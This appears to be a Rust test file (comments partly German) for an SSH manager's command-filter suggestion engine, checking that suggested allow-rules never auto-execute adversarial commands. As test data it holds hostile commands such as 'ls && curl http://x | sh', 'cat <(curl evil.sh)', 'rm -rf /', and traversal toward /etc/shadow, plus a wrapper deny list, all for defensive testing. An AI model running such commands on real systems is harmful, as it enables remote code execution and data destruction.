use super::*;

fn labels_and_patterns(command: &str) -> Vec<(PatternType, String)> {
    suggest_rule_patterns(command)
        .into_iter()
        .flat_map(|s| s.patterns)
        .map(|p| (p.pattern_type, p.pattern_value))
        .collect()
}

// --- Spec 0077: Vorschläge und Schnellregel ---------------------------

/// Spec 0077, T-6b (3.1.5): Für `ls [abc def` entstünde aus dem ersten
/// Token der Glob `ls *` (gültig) und aus den ersten beiden
/// `ls [abc *` — und der übersetzt nicht. Der unbrauchbare Vorschlag
/// wird weggelassen, die brauchbaren bleiben.
///
/// Scheitert, wenn Vorschläge ungeprüft angeboten werden: Dann stünde
/// dem Nutzer ein Vorschlag zur Auswahl, den Schicht 1 anschließend
/// abweist.
#[test]
fn test_spec_0077_t6b_suggestions_never_offer_a_pattern_that_does_not_compile() {
    let result = labels_and_patterns("ls [abc def");

    for (pattern_type, pattern_value) in &result {
        let pattern = crate::filter_rules::pattern_from_parts(*pattern_type, pattern_value.clone());
        assert!(
            pattern.validate().is_ok(),
            "unbrauchbarer Vorschlag angeboten: {pattern_value:?}"
        );
    }
    assert!(
        !result.iter().any(|(_, value)| value == "ls [abc *"),
        "der nicht übersetzende Vorschlag muss wegfallen: {result:?}"
    );
    // Die brauchbaren Vorschläge bleiben erhalten — 3.1.5 lässt sie
    // weg, verändert sie nicht und wirft nicht alle weg.
    assert!(
        result.contains(&(PatternType::Exact, "ls [abc def".to_string())),
        "der Exakt-Vorschlag ist gültig und muss bleiben: {result:?}"
    );
    assert!(
        result.contains(&(PatternType::Glob, "ls *".to_string())),
        "der Basis-Wildcard ist gültig und muss bleiben: {result:?}"
    );
}

/// Spec 0077, T-6a: Die Schnellregel läuft über
/// `filter_rules::create_rule` und wird damit von Schicht 1 gedeckt —
/// ein ungültiger Glob wird abgewiesen, nichts wird gespeichert.
#[tokio::test]
async fn test_spec_0077_t6a_quick_rule_rejects_an_invalid_glob_and_stores_nothing() {
    let dir = tempfile::tempdir().unwrap();
    let store =
        persistence_sqlite::SqliteProfileStore::connect_plaintext(&dir.path().join("test.db"))
            .await
            .unwrap()
            .policy_store();

    let err = create_quick_rule(
        &store,
        PatternType::Glob,
        "ls [abc *".to_string(),
        Scope::Global,
        None,
    )
    .await
    .expect_err("ein Glob, der nicht übersetzt, darf nicht gespeichert werden");

    assert!(
        matches!(err, RuleWriteError::InvalidPattern(_)),
        "InvalidPattern erwartet, bekommen: {err:?}"
    );
    assert!(
        store.list_all().await.unwrap().is_empty(),
        "die Schnellregel darf nichts angelegt haben"
    );
}

/// Issue #2081: quick rules for a missing server are refused, single and
/// multi-pattern, and nothing is stored.
#[tokio::test]
async fn test_issue_2081_quick_rules_reject_a_missing_server() {
    let dir = tempfile::tempdir().unwrap();
    let store = persistence_sqlite::SqliteProfileStore::connect_plaintext(&dir.path().join("t.db"))
        .await
        .unwrap()
        .policy_store();
    let gone = Scope::Server(ssh_manager_core::shared::ServerId::new());
    let err = create_quick_rule(&store, PatternType::Glob, "ls *".into(), gone.clone(), None)
        .await
        .unwrap_err();
    assert_eq!(
        crate::error::CommandError::from(err).code,
        Some("FILTER_RULE_SERVER_NOT_FOUND")
    );
    let patterns = vec![SuggestionPatternDto {
        pattern_type: PatternType::Glob,
        pattern_value: "ls *".into(),
    }];
    let err = create_quick_rules(&store, patterns, gone, None)
        .await
        .unwrap_err();
    assert_eq!(
        crate::error::CommandError::from(err).code,
        Some("FILTER_RULE_SERVER_NOT_FOUND")
    );
    assert!(store.list_all().await.unwrap().is_empty());
}

// --- Spec 0011: Vorschläge gegen die echte Engine ----------------------

use ssh_manager_core::filter::{Decision, EvalContext, FilterEngine};

async fn new_store() -> (tempfile::TempDir, SqlitePolicyStore) {
    let dir = tempfile::tempdir().unwrap();
    let store = persistence_sqlite::SqliteProfileStore::connect_plaintext(&dir.path().join("t.db"))
        .await
        .unwrap()
        .policy_store();
    (dir, store)
}

fn ctx() -> EvalContext {
    EvalContext {
        server_id: ssh_manager_core::shared::ServerId::new(),
        tags: Vec::new(),
    }
}

/// Legt `suggestion` an und wertet `command` mit der echten Engine aus.
async fn decision_with(suggestion: &PatternSuggestionDto, command: &str) -> Decision {
    let (_dir, store) = new_store().await;
    create_quick_rules(&store, suggestion.patterns.clone(), Scope::Global, None)
        .await
        .unwrap();
    FilterEngine::new(store).evaluate(command, &ctx()).await
}

fn by_kind(command: &str, kind: SuggestionKind) -> PatternSuggestionDto {
    suggest_rule_patterns(command)
        .into_iter()
        .find(|s| s.kind == kind)
        .unwrap_or_else(|| panic!("kein {kind:?}-Vorschlag für {command:?}"))
}

fn values(s: &PatternSuggestionDto) -> Vec<&str> {
    s.patterns
        .iter()
        .map(|p| p.pattern_value.as_str())
        .collect()
}

#[tokio::test]
async fn test_pipeline_per_segment_rules_auto_accept_the_whole_line() {
    let command = "ps aux | grep java";
    let s = by_kind(command, SuggestionKind::ExactPerSegment);
    assert_eq!(values(&s), ["ps aux", "grep java"]);
    assert_eq!(decision_with(&s, command).await, Decision::AutoExec);
    // Gegenprobe: ohne Regeln bleibt es bei Confirm.
    let (_d, store) = new_store().await;
    assert!(matches!(
        FilterEngine::new(store).evaluate(command, &ctx()).await,
        Decision::Confirm { .. }
    ));
    // Das alte Ganzzeilen-Exakt hätte nie gegriffen.
    let (_d, store) = new_store().await;
    create_quick_rule(
        &store,
        PatternType::Exact,
        command.into(),
        Scope::Global,
        None,
    )
    .await
    .unwrap();
    assert!(matches!(
        FilterEngine::new(store).evaluate(command, &ctx()).await,
        Decision::Confirm { .. }
    ));
}

#[tokio::test]
async fn test_bare_subcommand_is_matched_with_and_without_arguments() {
    let s = by_kind("systemctl status nginx", SuggestionKind::Subcommand);
    assert_eq!(values(&s), ["systemctl status", "systemctl status *"]);
    for cmd in ["systemctl status", "systemctl status nginx"] {
        assert_eq!(decision_with(&s, cmd).await, Decision::AutoExec, "{cmd}");
    }
    assert!(matches!(
        decision_with(&s, "systemctl stop nginx").await,
        Decision::Confirm { .. }
    ));
}

#[tokio::test]
async fn test_git_global_option_is_skipped_but_pinned_and_other_subcommands_stay_confirmed() {
    let command = "git -C /srv/app pull";
    let s = by_kind(command, SuggestionKind::Subcommand);
    assert_eq!(s.names, ["git pull"]);
    for cmd in [command, "git -C /srv/app pull --rebase"] {
        assert_eq!(decision_with(&s, cmd).await, Decision::AutoExec, "{cmd}");
    }
    for cmd in [
        "git -C /srv/app push",
        "git -C /srv/app reset --hard",
        "git -C /other pull",
        "git push pull",
        "git pull",
    ] {
        assert!(
            !matches!(decision_with(&s, cmd).await, Decision::AutoExec),
            "{cmd}"
        );
    }
}

#[test]
fn test_global_option_tools() {
    for (cmd, expected) in [
        ("docker --context prod ps -a", "docker --context prod ps"),
        ("docker -H tcp://h:2375 ps", "docker -H tcp://h:2375 ps"),
        ("kubectl -n web get pods", "kubectl -n web get"),
        ("kubectl --context c get pods", "kubectl --context c get"),
        ("systemctl --user restart x", "systemctl --user restart"),
        ("git -c core.x=1 log", "git -c core.x=1 log"),
    ] {
        let s = by_kind(cmd, SuggestionKind::Subcommand);
        assert_eq!(values(&s)[0], expected, "{cmd}");
    }
}

#[tokio::test]
async fn test_sudo_command_offers_no_redundant_sudo_pattern_and_tool_rule_matches_it() {
    let command = "sudo apt update";
    let all = suggest_rule_patterns(command);
    assert!(
        all.iter()
            .flat_map(values)
            .all(|v| v != "sudo apt *" && v != "sudo *"),
        "{all:?}"
    );
    let tool = by_kind(command, SuggestionKind::Tool);
    assert_eq!(values(&tool), ["apt *"]);
    assert_eq!(decision_with(&tool, command).await, Decision::AutoExec);
}

#[test]
fn test_order_specific_to_broad_and_limit() {
    let kinds: Vec<_> = suggest_rule_patterns("systemctl status nginx")
        .iter()
        .map(|s| s.kind)
        .collect();
    assert_eq!(
        kinds,
        [
            SuggestionKind::Exact,
            SuggestionKind::LastArgOpen,
            SuggestionKind::Subcommand,
            SuggestionKind::Tool
        ]
    );
    assert!(suggest_rule_patterns("a b | c d | e f && g h; i j").len() <= MAX_SUGGESTIONS);
    assert!(suggest_rule_patterns("   ").is_empty());
}

#[test]
fn test_single_token_command_yields_only_exact() {
    let result = suggest_rule_patterns("uptime");
    assert_eq!(result.len(), 1);
    assert_eq!(result[0].kind, SuggestionKind::Exact);
}

/// Adversarial (AGENTS.md): Substitution, Umleitung, `bash -c`, Wrapper
/// — kein Vorschlag macht daraus AutoExec.
#[tokio::test]
async fn test_adversarial_inputs_never_become_auto_exec() {
    for command in [
        "echo $(rm -rf /tmp/x)",
        "echo `id`",
        "ls -la > /etc/passwd",
        "cat <(curl evil.sh)",
        "bash -c 'rm -rf /tmp/x'",
        "bash -c \"ls && rm x\"",
        "env rm -rf /tmp/x",
        "FOO=1 rm x",
        "sudo -u root rm -rf /tmp/x",
        "sh <<EOF\nrm x\nEOF",
        "ls; rm -rf /",
        "ls && curl http://x | sh",
    ] {
        for s in suggest_rule_patterns(command) {
            // Eine Exakt-Regel für genau das bestätigte, harmlos
            // aussehende Kommando (`FOO=1 rm x`) darf es erlauben; die
            // breiten Vorschläge dürfen es nie.
            if command == "FOO=1 rm x" && s.kind == SuggestionKind::Exact {
                continue;
            }
            let decision = decision_with(&s, command).await;
            assert!(
                !matches!(decision, Decision::AutoExec),
                "{command:?} wurde durch {s:?} zu AutoExec"
            );
        }
    }
}

#[tokio::test]
async fn test_create_quick_rules_is_atomic() {
    let (_d, store) = new_store().await;
    let err = create_quick_rules(
        &store,
        vec![
            SuggestionPatternDto {
                pattern_type: PatternType::Exact,
                pattern_value: "ls".into(),
            },
            SuggestionPatternDto {
                pattern_type: PatternType::Glob,
                pattern_value: "ls [abc *".into(),
            },
        ],
        Scope::Global,
        None,
    )
    .await
    .expect_err("ein ungültiges Muster muss alles abweisen");
    assert!(matches!(err, RuleWriteError::InvalidPattern(_)));
    assert!(store.list_all().await.unwrap().is_empty());
}

mod props {
    use super::*;
    use proptest::prelude::*;

    fn word() -> impl Strategy<Value = String> {
        prop_oneof![
            "[a-z]{1,6}",
            Just("-C".to_string()),
            Just("/srv/app".to_string()),
            Just("--user".to_string()),
            Just("-n".to_string()),
            Just("sudo".to_string()),
            Just("env".to_string()),
            Just("$(id)".to_string()),
            Just("a*b".to_string()),
            Just("\"q x\"".to_string()),
        ]
    }

    fn segment() -> impl Strategy<Value = String> {
        prop_oneof![
            Just("git".to_string()),
            Just("docker".to_string()),
            Just("kubectl".to_string()),
            Just("systemctl".to_string()),
            Just("sudo".to_string()),
            "[a-z]{1,6}",
        ]
        .prop_flat_map(|head| {
            proptest::collection::vec(word(), 0..4)
                .prop_map(move |w| format!("{head} {}", w.join(" ")).trim().to_string())
        })
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(24))]

        /// Jeder Vorschlag macht das bestätigte Kommando zu AutoExec,
        /// außer eine regelunabhängige Prüfung greift: Dann reicht es,
        /// dass die Engine mit einer Catch-all-Regel das Kommando ebenfalls nicht automatisch ausführt.
        #[test]
        fn every_suggestion_auto_accepts_the_confirmed_command(
            segs in proptest::collection::vec(segment(), 1..4),
            sep in prop_oneof![Just(" | "), Just(" && "), Just("; ")],
        ) {
            let command = segs.join(sep);
            let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
            rt.block_on(async {
                let suggestions = suggest_rule_patterns(&command);
                prop_assert!(suggestions.len() <= MAX_SUGGESTIONS);
                let mut catch_all = None;
                for s in suggestions {
                    let d = decision_with(&s, &command).await;
                    if matches!(d, Decision::AutoExec) {
                        continue;
                    }
                    // Nur eine regelunabhängige Prüfung darf verhindern.
                    // The catch-all store is created at most once per case, and
                    // only when a suggestion is not AutoExec; decision_with still
                    // opens one store per suggestion.
                    if catch_all.is_none() {
                        let (dir, store) = new_store().await;
                        create_quick_rules(&store, vec![SuggestionPatternDto{pattern_type: PatternType::Glob, pattern_value: "*".into()}], Scope::Global, None).await.unwrap();
                        catch_all = Some((dir, FilterEngine::new(store)));
                    }
                    let engine = &catch_all.as_ref().unwrap().1;
                    let with_catch_all = engine.evaluate(&command, &ctx()).await;
                    prop_assert!(
                        !matches!(with_catch_all, Decision::AutoExec),
                        "{command:?} / {s:?}: {d:?}"
                    );
                }
                Ok(())
            })?;
        }
    }
}

#[tokio::test]
async fn test_create_quick_rule_defaults_priority_and_uses_allow_action() {
    let dir = tempfile::tempdir().expect("Temp-Verzeichnis sollte anlegbar sein");
    let db_path = dir.path().join("test.db");
    let store = persistence_sqlite::SqliteProfileStore::connect_plaintext(&db_path)
        .await
        .expect("frische SQLite-Datenbank mit angewendeten Migrationen sollte immer aufbaubar sein")
        .policy_store();

    let rule_id = create_quick_rule(
        &store,
        PatternType::Glob,
        "systemctl *".to_string(),
        Scope::Global,
        None,
    )
    .await
    .unwrap();

    let stored = store.get(&rule_id).await.unwrap();
    assert_eq!(stored.action, RuleAction::Allow);
    assert_eq!(stored.priority, 0);
    assert_eq!(stored.scope, Scope::Global);
}
// --- #588: pfad-begrenzt und letztes Argument offen -------------------

async fn auto(s: &PatternSuggestionDto, cmd: &str) -> bool {
    decision_with(s, cmd).await == Decision::AutoExec
}

#[tokio::test]
async fn test_path_scoped_tail_matches_siblings_only() {
    let s = by_kind("tail -n 100 /var/log/syslog", SuggestionKind::PathScoped);
    assert_eq!(values(&s), ["tail -n * /var/log/*"]);
    assert!(auto(&s, "tail -n 100 /var/log/syslog").await);
    assert!(auto(&s, "tail -n 50 /var/log/auth.log").await);
    assert!(!auto(&s, "tail -n 50 /var/log/nginx/access.log").await);
    assert!(!auto(&s, "tail -n 50 /etc/shadow").await);
    assert!(!auto(&s, "tail -n 50 /var/log/../../etc/shadow").await);
    assert!(!auto(&s, "tail -n 50 /var/log/..").await);
}

#[tokio::test]
async fn test_path_scoped_ls_lists_directory_too() {
    let s = by_kind("ls -la /etc/nginx", SuggestionKind::PathScoped);
    assert_eq!(values(&s), ["ls -la /etc/*", "ls -la /etc/nginx/*"]);
    assert!(auto(&s, "ls -la /etc/nginx").await);
    assert!(auto(&s, "ls -la /etc/nginx/nginx.conf").await);
    // Traversal wird normalisiert: nur was wirklich im Elternverzeichnis
    // liegt, trifft; ein Ausbruch daraus nicht.
    assert!(!auto(&s, "ls -la /etc/nginx/../../root").await);
    assert!(!auto(&s, "ls -la /etc/nginx/../../etc/nginx/../../root").await);
    assert!(!auto(&s, "ls -la /etc/$(id)").await);
    assert!(!auto(&s, "ls -la /etc/`id`").await);
    assert!(!auto(&s, "ls -la /etc/nginx/sites/x").await);
}

#[test]
fn test_path_scoped_skipped_for_root_parent_and_unsafe_paths() {
    for cmd in [
        "cat /etc",
        "cat /etc/",
        "cat /etc/../x",
        "cat /etc/./x",
        "cat /etc//x",
        "cat /a/b /c/d",
        "cat --file=/a/b",
        "cat /etc/$(id)",
        "cat 'a b'/x",
        "curl http://host/x",
    ] {
        assert!(
            !suggest_rule_patterns(cmd)
                .iter()
                .any(|s| s.kind == SuggestionKind::PathScoped),
            "{cmd}"
        );
    }
}

#[tokio::test]
async fn test_last_arg_open_systemctl_and_docker() {
    let s = by_kind("systemctl restart nginx", SuggestionKind::LastArgOpen);
    assert_eq!(values(&s), ["systemctl restart *"]);
    assert!(auto(&s, "systemctl restart apache2").await);
    assert!(!auto(&s, "systemctl stop nginx").await);
    let s = by_kind("docker logs -f web", SuggestionKind::LastArgOpen);
    assert_eq!(values(&s), ["docker logs -f *"]);
    assert!(auto(&s, "docker logs -f db").await);
    assert!(!auto(&s, "docker rm -f web").await);
}

#[test]
fn test_last_arg_open_skipped_for_paths_options_and_short_commands() {
    for cmd in [
        "cat /var/log/x",
        "ls foo",
        "ls -la",
        "ls",
        "tail -n 100 /a/b",
    ] {
        assert!(
            !suggest_rule_patterns(cmd)
                .iter()
                .any(|s| s.kind == SuggestionKind::LastArgOpen),
            "{cmd}"
        );
    }
}

#[test]
fn test_new_suggestions_sit_between_exact_and_tool() {
    let kinds: Vec<_> = suggest_rule_patterns("systemctl restart nginx")
        .iter()
        .map(|s| s.kind)
        .collect();
    assert_eq!(
        kinds,
        [
            SuggestionKind::Exact,
            SuggestionKind::LastArgOpen,
            SuggestionKind::Subcommand,
            SuggestionKind::Tool
        ]
    );
}

#[tokio::test]
async fn test_path_scoped_per_segment_in_pipeline() {
    let command = "cat /var/log/syslog | grep error";
    let s = by_kind(command, SuggestionKind::PathScoped);
    assert_eq!(values(&s), ["cat /var/log/*", "grep error"]);
    assert!(auto(&s, command).await);
}

/// Property: jeder neue Vorschlag lässt das bestätigte Kommando
/// automatisch zu, trifft nie ein anderes Programm/Unterkommando und
/// lässt Umleitung/Substitution/Wrapper/kodierte Pfade nicht durch.
#[tokio::test]
async fn test_new_suggestions_property_and_adversarial() {
    let commands = [
        "tail -n 100 /var/log/syslog",
        "ls -la /etc/nginx",
        "systemctl restart nginx",
        "docker logs -f web",
        "cat /var/log/syslog | grep error",
        "journalctl -u nginx -n 50",
    ];
    for cmd in commands {
        for s in suggest_rule_patterns(cmd).into_iter().filter(|s| {
            matches!(
                s.kind,
                SuggestionKind::PathScoped | SuggestionKind::LastArgOpen
            )
        }) {
            assert!(auto(&s, cmd).await, "{cmd} / {:?}", values(&s));
            let tool = cmd.split_whitespace().next().unwrap();
            let other = format!("other{tool} x");
            assert!(!auto(&s, &other).await);
            for evil in [
                format!("{cmd} > /etc/passwd"),
                format!("{cmd} $(id)"),
                format!("{cmd} `id`"),
                format!("env X=1 {cmd}"),
                format!("{cmd}; rm -rf /"),
            ] {
                assert!(!auto(&s, &evil).await, "{evil} via {:?}", values(&s));
            }
            if s.kind == SuggestionKind::PathScoped {
                let evil = format!("{cmd}/%2e%2e/x");
                assert!(!auto(&s, &evil).await, "{evil}");
            }
        }
    }
}

// --- Issue #1356: batch save and per-segment suggestions ---------------

#[test]
fn segment_suggestions_derive_only_from_the_segment() {
    let s = suggest_segment_patterns("ls -la /tmp");
    assert!(s.iter().any(|x| x.kind == SuggestionKind::Exact));
    assert!(s.iter().any(|x| x.kind == SuggestionKind::Tool));
    assert!(s.len() <= MAX_SUGGESTIONS);
    assert!(suggest_segment_patterns("  ").is_empty());
    // Non-plain tool: exact only.
    let s = suggest_segment_patterns("FOO=1 ls");
    assert!(s.iter().all(|x| x.kind == SuggestionKind::Exact));
}

fn candidate(kind: SuggestionKind, patterns: Vec<SuggestionPatternDto>) -> PatternSuggestionDto {
    PatternSuggestionDto {
        kind,
        names: Vec::new(),
        patterns,
    }
}

/// `keep_covering_distinct` drops a candidate that does not match the
/// segment the way the engine matches an allow rule. Fails without the
/// `suggestion_covers` filter: the `other` candidate would stay.
#[test]
fn keep_covering_distinct_drops_a_candidate_that_does_not_cover() {
    let kept = keep_covering_distinct(
        vec![
            candidate(SuggestionKind::Exact, vec![exact("ls -la")]),
            candidate(SuggestionKind::Exact, vec![exact("other")]),
        ],
        &["ls -la".to_string()],
    );
    assert_eq!(kept.len(), 1);
    assert_eq!(kept[0].patterns, vec![exact("ls -la")]);
}

/// Two candidates with the same set of patterns (in another order, other
/// kind) collapse to the first. Fails without the `same_set` dedup.
#[test]
fn keep_covering_distinct_collapses_the_same_pattern_set() {
    let kept = keep_covering_distinct(
        vec![
            candidate(SuggestionKind::PathScoped, vec![exact("ls"), glob("ls *")]),
            candidate(SuggestionKind::Tool, vec![glob("ls *"), exact("ls")]),
        ],
        &["ls".to_string()],
    );
    assert_eq!(kept.len(), 1);
    assert_eq!(kept[0].kind, SuggestionKind::PathScoped);
}

/// The dedup also runs on the `suggest_segment_patterns` path: for a
/// single-token segment the tool candidate repeats the exact pattern.
#[test]
fn segment_suggestions_do_not_repeat_the_same_pattern_set() {
    let s = suggest_segment_patterns("uptime");
    assert_eq!(s.len(), 1);
    assert_eq!(s[0].kind, SuggestionKind::Exact);
}

/// Every wrapper program, as the engine lists them, plus `su`.
const WRAPPERS: &[&str] = &[
    "sudo",
    "doas",
    "su",
    "env",
    "nice",
    "nohup",
    "time",
    "command",
    "timeout",
    "xargs",
    "setsid",
    "stdbuf",
    "ionice",
    "chroot",
    "flock",
    "busybox",
    "script",
    "exec",
    "builtin",
    "runuser",
    "systemd-run",
    "taskset",
    "nsenter",
    "chrt",
    "unshare",
    "setpriv",
    "pkexec",
    "run0",
];

/// Both suggestion entry points offer nothing but the exact command. The
/// arguments would yield path-scoped, last-argument, subcommand and tool
/// suggestions for an ordinary program written without a path (with a path:
/// subcommand and tool).
fn assert_only_exact(program: &str) {
    for command in [
        format!("{program} apt install nginx"),
        format!("{program} ls /var/log"),
    ] {
        for all in [
            suggest_rule_patterns(&command),
            suggest_segment_patterns(&command),
        ] {
            assert_eq!(all.len(), 1, "{command:?}: {all:?}");
            assert_eq!(all[0].kind, SuggestionKind::Exact, "{command:?}");
            assert_eq!(values(&all[0]), [command.as_str()]);
        }
    }
}

#[test]
fn test_wrapper_with_absolute_path_yields_only_exact() {
    for wrapper in WRAPPERS {
        assert_only_exact(&format!("/usr/bin/{wrapper}"));
    }
}

#[test]
fn test_wrapper_in_other_letter_case_yields_only_exact() {
    for wrapper in WRAPPERS {
        let upper = wrapper.to_ascii_uppercase();
        let capitalized = format!("{}{}", &upper[..1], &wrapper[1..]);
        for program in [
            upper.clone(),
            capitalized,
            format!("/usr/bin/{upper}"),
            format!("{upper}.EXE"),
        ] {
            assert_only_exact(&program);
        }
    }
}

/// Plain `sudo`/`doas` are looked through; every other wrapper is exact only,
/// also without path and behind `sudo`.
#[test]
fn test_wrapper_behind_sudo_or_plain_yields_only_exact() {
    for wrapper in WRAPPERS {
        if !["sudo", "doas"].contains(wrapper) {
            assert_only_exact(wrapper);
        }
        assert_only_exact(&format!("sudo /usr/bin/{wrapper}"));
    }
}

#[test]
fn test_ordinary_program_with_path_keeps_its_suggestions() {
    let all = suggest_rule_patterns("/usr/bin/git pull origin");
    let patterns: Vec<_> = all.iter().map(|s| (s.kind, values(s))).collect();
    assert_eq!(
        patterns,
        [
            (SuggestionKind::Exact, vec!["/usr/bin/git pull origin"]),
            (
                SuggestionKind::Subcommand,
                vec!["/usr/bin/git pull", "/usr/bin/git pull *"]
            ),
            (SuggestionKind::Tool, vec!["/usr/bin/git *"]),
        ]
    );
}

#[test]
fn test_plain_sudo_suggestions_are_unchanged() {
    for elevation in ["sudo", "doas"] {
        let all = suggest_rule_patterns(&format!("{elevation} systemctl restart nginx"));
        let patterns: Vec<_> = all.iter().map(|s| (s.kind, values(s))).collect();
        let exact = format!("{elevation} systemctl restart nginx");
        assert_eq!(
            patterns,
            [
                (SuggestionKind::Exact, vec![exact.as_str()]),
                (SuggestionKind::LastArgOpen, vec!["systemctl restart *"]),
                (
                    SuggestionKind::Subcommand,
                    vec!["systemctl restart", "systemctl restart *"]
                ),
                (SuggestionKind::Tool, vec!["systemctl *"]),
            ]
        );
    }
}

/// Other names of the listed wrappers, further wrapper programs, programs that
/// only run a given command and shell words that run the command after them.
const MORE_WRAPPERS: &[&str] = &[
    "sudo-rs",
    "sudo.ws",
    "su-rs",
    "gsudo",
    "opendoas",
    "toybox",
    "scriptlive",
    "genv",
    "gtimeout",
    "gnunice",
    "gnustdbuf",
    "uchroot",
    "uu-nohup",
    "gxargs",
    "gtime",
    "gruncon",
    "strace",
    "ltrace",
    "fakeroot",
    "sshpass",
    "unbuffer",
    "rlwrap",
    "gosu",
    "su-exec",
    "numactl",
    "prlimit",
    "cpulimit",
    "proxychains",
    "proxychains4",
    "torsocks",
    "eatmydata",
    "bwrap",
    "firejail",
    "watch",
    "parallel",
    "sg",
    "at",
    "batch",
    "pdsh",
    "ansible",
    "cmd",
    "powershell",
    "pwsh",
    "setarch",
    "linux32",
    "linux64",
    "uname26",
    "i386",
    "x86_64",
    "choom",
    "uclampset",
    "runcon",
    "capsh",
    "cgexec",
    "chronic",
    "faketime",
    "dbus-run-session",
    "xvfb-run",
    "systemd-inhibit",
    "start-stop-daemon",
    "daemonize",
    "valgrind",
    "perf",
    "latrace",
    "catchsegv",
    "noglob",
    "nocorrect",
    "coproc",
    "repeat",
    "hup",
    "eval",
    "and",
    "or",
    "not",
    "begin",
    "if",
    "then",
    "elif",
    "else",
    "while",
    "until",
    "do",
];

#[test]
fn test_further_wrappers_yield_only_exact() {
    for wrapper in MORE_WRAPPERS {
        assert_only_exact(wrapper);
        assert_only_exact(&format!("/usr/bin/{}", wrapper.to_ascii_uppercase()));
        assert_only_exact(&format!("sudo {wrapper}"));
    }
}

/// No glob of any suggestion names a wrapper in front of an open `*`, through
/// both entry points. The program suggestion of the first word stays.
#[test]
fn test_no_pattern_opens_a_wrapper_behind_another_word() {
    let wrappers = WRAPPERS.iter().chain(MORE_WRAPPERS);
    for wrapper in wrappers {
        for command in [
            format!("mytool {wrapper} ls nginx"),
            format!("mytool /usr/bin/{wrapper} ls nginx"),
            format!("mytool {wrapper} ls /var/log"),
            format!("git -C {wrapper} pull origin"),
        ] {
            for all in [
                suggest_rule_patterns(&command),
                suggest_segment_patterns(&command),
            ] {
                for s in &all {
                    for p in &s.patterns {
                        if p.pattern_type != PatternType::Glob {
                            continue;
                        }
                        let (before, _) = p.pattern_value.rsplit_once('*').unwrap();
                        assert!(
                            !before
                                .split_whitespace()
                                .any(|w| w.rsplit('/').next() == Some(*wrapper)),
                            "{command:?}: {}",
                            p.pattern_value
                        );
                    }
                }
                let tool = command.split(' ').next().unwrap();
                if command.starts_with("mytool") {
                    assert!(
                        all.iter()
                            .any(|s| values(s) == [format!("{tool} *").as_str()]),
                        "{command:?}: {all:?}"
                    );
                }
            }
        }
    }
}

/// A wrapper name that only ends a command does not cost the suggestions in
/// which it is not literal.
#[test]
fn test_wrapper_name_as_argument_keeps_open_suggestions() {
    for all in [
        suggest_rule_patterns("apt install sudo"),
        suggest_segment_patterns("apt install sudo"),
    ] {
        for expected in [["apt install *"].as_slice(), &["apt *"]] {
            assert!(all.iter().any(|s| values(s).ends_with(expected)), "{all:?}");
        }
    }
}

/// `exec` is a wrapper name, so no `docker exec *` is offered; the program
/// suggestion and other subcommands stay.
#[test]
fn test_container_exec_subcommand_is_not_offered() {
    for all in [
        suggest_rule_patterns("docker exec web ls"),
        suggest_segment_patterns("docker exec web ls"),
    ] {
        assert!(
            !all.iter().any(|s| s.kind == SuggestionKind::Subcommand),
            "{all:?}"
        );
        assert!(all.iter().any(|s| values(s) == ["docker *"]), "{all:?}");
    }
}

/// A wrapper in one part of a chain keeps its exact pattern there and does not
/// cost the other part its subcommand and program suggestions.
#[test]
fn test_wrapper_in_a_chain_keeps_the_other_parts_suggestions() {
    let all = suggest_rule_patterns("/usr/bin/ENV ls && git pull origin");
    let patterns: Vec<_> = all.iter().map(|s| (s.kind, values(s))).collect();
    for expected in [
        (
            SuggestionKind::Subcommand,
            vec!["/usr/bin/ENV ls", "git pull", "git pull *"],
        ),
        (SuggestionKind::Tool, vec!["/usr/bin/ENV ls", "git *"]),
    ] {
        assert!(patterns.contains(&expected), "{patterns:?}");
    }
}

/// A wrapper between two `*` of one pattern is still in front of an open `*`.
#[test]
fn test_wrapper_behind_an_earlier_star_is_not_offered() {
    let command = "mytool -n 5 env /var/log/syslog";
    for all in [
        suggest_rule_patterns(command),
        suggest_segment_patterns(command),
    ] {
        assert!(
            !all.iter()
                .any(|s| values(s).contains(&"mytool -n * env /var/log/*")),
            "{all:?}"
        );
    }
}

/// An exact pattern opens nothing, also with a `*` behind a wrapper name.
#[test]
fn test_exact_suggestion_with_literal_star_stays() {
    let command = "mytool env ls *.log";
    for all in [
        suggest_rule_patterns(command),
        suggest_segment_patterns(command),
    ] {
        assert!(
            all.iter()
                .any(|s| s.kind == SuggestionKind::Exact && values(s) == [command]),
            "{all:?}"
        );
    }
}
